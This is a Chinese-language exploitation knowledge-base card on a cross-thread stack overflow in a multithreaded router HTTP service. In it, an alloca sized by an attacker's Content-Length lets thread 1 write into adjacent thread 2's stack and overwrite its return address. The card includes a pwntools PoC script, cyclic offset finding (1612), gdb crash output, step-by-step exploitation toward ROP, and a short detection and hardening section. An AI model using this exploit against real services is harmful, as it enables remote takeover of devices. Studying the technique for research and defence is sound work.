---
id: binary-pwn-stack-multithread-adjacent-thread-stack-cross-thread-return-overwrite
title: 多线程 Web 服务线程栈相邻（pthread_attr_setstacksize 固定 0x20000）：线程 1 用 alloca 抬栈的溢出跨进相邻线程 2 的线程栈，cyclic 定偏移改其返回地址，关闭 s2 触发线程 2 返回即控 EIP
type: scenario
domain: binary
path: binary/pwn/stack
technique: multithread-adjacent-thread-stack-cross-thread-return-overwrite-cyclic
tags:
- pwn
- stack
- multithread
- pthread
- thread-stack
- cross-thread
- alloca
- cyclic
- rop
- www
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1485
  verified_at: '2026-12-21T18:34:21+08:00'
  notes: 已对照原文全文及 18 张图核对：alloca(content_length+1) 与 istream::read、线程栈 0x20000、线程 1 抬栈溢出写入相邻线程 2 线程栈、EIP 0x71616164 与 cyclic_find=1612、BBBB 复验偏移均一致；无产品/厂商名；原文未给受影响版本
url: /docs/binary/pwn/stack/binary-pwn-stack-multithread-adjacent-thread-stack-cross-thread-return-overwrite/
draft: false
kb_aliases:
- 线程栈相邻
- 跨线程栈溢出
- 多线程栈溢出
- 线程栈 0x20000
- pthread_attr_setstacksize 相邻线程栈
- 跨线程覆盖返回地址
- 线程 1 溢出打线程 2
- 多连接线程栈布局
- 线程栈地址差固定
- alloca 抬栈跨线程
---

## 一句话结论

每连接一线程的服务（原文某路由器系统的 `www` HTTP 服务，`pthread_attr_setstacksize(&threadAttr, 0x20000)`）里，同一进程的线程栈按线程创建顺序相邻排列、间距固定；在连接 s1 的线程 1 中触发 alloca 抬栈溢出（`alloca(content_length + 1)`，Content-Length 来自请求头），写入会越过自己线程栈的边界落到相邻线程 2 的线程栈上。用 s1 发 `cyclic(0x2000)` 后关闭 s2 让线程 2 的 read 返回，崩溃 EIP=0x71616164 → `cyclic_find` = 1612；把 s1 的写入换成 `cyclic(1612) + "BBBB"` 再关 s2，线程 2 返回即跳到 0x42424242 —— EIP 被控，可继续 ROP。

## 原理

- **漏洞面（原文「能力」）**：处理请求时 `Headers::getHeader(this, "content-length", &content_length)` 取到攻击者给的 Content-Length，随后 `v4 = alloca(content_length + 1); v5 = istream::read((this + 8), &v7, content_length);`（`istream::read` 读满 content_length 字节才返回）—— alloca 大小与 read 长度都由 Content-Length 决定。
- **为什么不能只靠单线程栈**：栈的高地址侧是命令行参数/环境变量，往里侧再过去是堆；堆与栈之间的地址不固定（原文图 02 进程内存布局），单线程内抬栈没有可预测的目标。
- **线程栈机制**：不同线程有各自的线程栈，线程栈位于进程栈空间内，按线程创建顺序依次排列；大小可指定（默认约 8MB）。原文小测试程序里两个 pthread 各自打印局部变量地址：thread2 0xb6d3f34c、thread1 0xb754034c，差固定 `0x801000`（≈ 8MB + 4KB guard）→ 线程栈相邻。线程栈大小可用 `pthread_attr_setstacksize` 指定。
- **本例线程栈大小**：`www` 的 main 里 `pthread_attr_init(&threadAttr); pthread_attr_setstacksize(&threadAttr, 0x20000u);` → 线程栈 0x20000（128KB），两个线程栈紧挨着，间距可预测。
- **布局**（原文图 05）：主线程「栈」在下，其上依次是「线程栈 1」「线程栈 2」。开两个 socket 连接 → 服务各起一个线程处理。
- **跨线程写**：线程 1 里 alloca 把 esp 抬高超过自己的线程栈，随后的 `istream::read` 写入区间就落进相邻线程 2 的线程栈 —— 「在 线程 1 中触发漏洞，我们就能修改 线程 2 的数据」。
- **目标与触发**：线程 2 此时阻塞在 read；改掉线程 2 线程栈上某个返回地址后，`s2.close()` 让线程 2 的 read 因 EOF 返回、函数返回时用被覆盖的返回地址 → EIP 控制。
- **定偏移**：线程栈大小 0x20000，用大一点的 cyclic（0x2000）试几次就能撞出偏移：崩溃时 EIP=0x71616164（cyclic 模式），`cyclic_find(0x71616164)` = 1612。改发 `cyclic(1612) + "BBBB"` 后 EIP=0x42424242 验证。
- **原文补充**：`istream::read` 的 `content_length` 要大于实际发送的 cyclic 长度（先发 0x20900 的 Content-Length 再只发 0x2000 字节），线程 1 的 read 保持阻塞，写进去的数据刚好铺到线程 2 的栈上；s2 的 Content-Length 0x100 让线程 2 也只阻塞在 read。

## 触发条件

- 多线程（每连接/每请求一线程）服务；线程栈大小固定、线程栈相邻且间距可预测（同版本固件/编译下固定）。
- 线程内存在由攻击者控制长度与内容的栈上写（本例 `alloca(content_length+1)` + `istream::read(..., content_length)`，Content-Length 为 HTTP 头可控）。
- 另一个连接线程（线程 2）在线程 1 写入期间存活并阻塞（其线程栈上有可被覆盖的返回地址）。
- 能主动关闭 s2 触发线程 2 的 read 返回（EOF/RST），并可用 cyclic 测出偏移。
- 服务端允许先发一个超大 Content-Length 再慢慢发 body（不因超时/长度不符提前断开）。

## 利用步骤

1. 看线程栈大小：反编译 main 找 `pthread_attr_setstacksize(&threadAttr, 0x20000u)`；或写测试程序打印两线程栈变量地址差（原文默认 8MB 时 `0x801000`）。
2. 建两个连接 s1、s2（→ 两个线程）。
3. s1 发 `POST /jsproxy HTTP/1.1\r\nContent-Length: 0x20900\r\n\r\n` → 线程 1 `alloca(0x20901)` 抬栈并阻塞在 read。
4. s2 发 `Content-Length: 0x100` 的请求头 → 线程 2 创建并阻塞在 read。
5. s1 只发 `cyclic(0x2000)`（远小于 0x20900，线程 1 的 read 不结束）→ 写入铺进线程 2 的线程栈。
6. `s2.close()` 触发线程 2 返回 → 崩溃 EIP=0x71616164，`cyclic_find(0x71616164)` → 1612。
7. s1 改发 `cyclic(1612) + "BBBB"`，关 s2 → EIP=0x42424242，确认偏移可精确控制返回地址，随后把 "BBBB" 换成 ROP 链。

## PoC

原文探测脚本（`makeHeader` 拼 Content-Length 的 HTTP 头）：

```python
from pwn import *

def makeHeader(num):
    return "POST /jsproxy HTTP/1.1\r\nContent-Length: " + str(num) + "\r\n\r\n"

s1 = remote("192.168.2.124", 80)
s2 = remote("192.168.2.124", 80)

s1.send(makeHeader(0x20900))
sleep(0.5)
pause()
s2.send(makeHeader(0x100))
sleep(0.5)
pause()

s1.send(cyclic(0x2000))
sleep(0.5)
pause()

s2.close()  # tigger
pause()
```

偏移计算与确认：

```python
>>> cyclic_find(0x71616164)
1612
```

```python
s1.send(cyclic(1612) + "BBBB")
sleep(0.5)
pause()
```

崩溃现场（原文 gdb）：`$eip : 0x71616164 ("daaq"?)`；调整后 `$eip : 0x42424242 ("BBBB")`。

## 变体与关联

- [[binary-pwn-stack-signed-alloca-negative-esp-lift-tbuf-overwrite-return-rop]]：同一 alloca 抬栈手法的单线程版本（负长度让 esp 反向抬升，callee 帧压到 caller 返回地址上）；本卡的目标是相邻线程的线程栈。
- [[binary-pwn-stack-thread-large-overflow-tls-stack-guard]]：线程栈大溢出写穿到线程栈顶 TLS 的同线程技巧，可对比线程栈布局。
- [[binary-pwn-stack-multithread-http-cross-connection-bss-reuse]]：多线程 HTTP 跨连接复用 BSS 的状态共享思路。
- [[binary-pwn-stack-alloca-int-wrap-huge-read-stack-overflow-rop]]：alloca 大小回绕导致的小分配+巨量 read。
- 变体：线程栈大小为 0x20000 时偏移按 cyclic 现测；线程池/固定线程数的服务也可以让一个线程溢出打另一个线程栈（线程栈相邻性同）；若两线程栈不相邻或开了 guard 页保护则需换目标。
- 边界：线程栈不相邻、间距随机、线程 2 先退出、或 Content-Length 被上限校验/提前超时断开时链不成立；跨线程覆盖到的返回地址之后还需可用的 ROP gadget。

## 检测与防御

- 根因是栈上 `alloca(content_length + 1)` 不设上限；服务端应限制 Content-Length 上限并对 header 值做校验，不使用 alloca 分配不可信长度（改堆分配 + 显式长度检查）。
- 线程栈配置：`pthread_attr_setstacksize` 过小（0x20000）让跨线程更容易；可给线程栈加 guard 页（mprotect PROT_NONE），或让线程栈之间留不可写间隔。
- 检测：单连接发超大 Content-Length 但只发少量 body 后长时间悬挂；同源 IP 的多个连接中后建的连接被异常关闭（RST）后服务进程崩溃，崩溃 EIP 为 cyclic 模式（如 0x71616164）；`istream::read` 读到大量自定义字节。
- 通用加固：ASLR、栈 canary（对跨线程目标作用有限）、非 PIE 基址迟早被泄；对线程栈做边界检查（超出栈范围立即终止）。
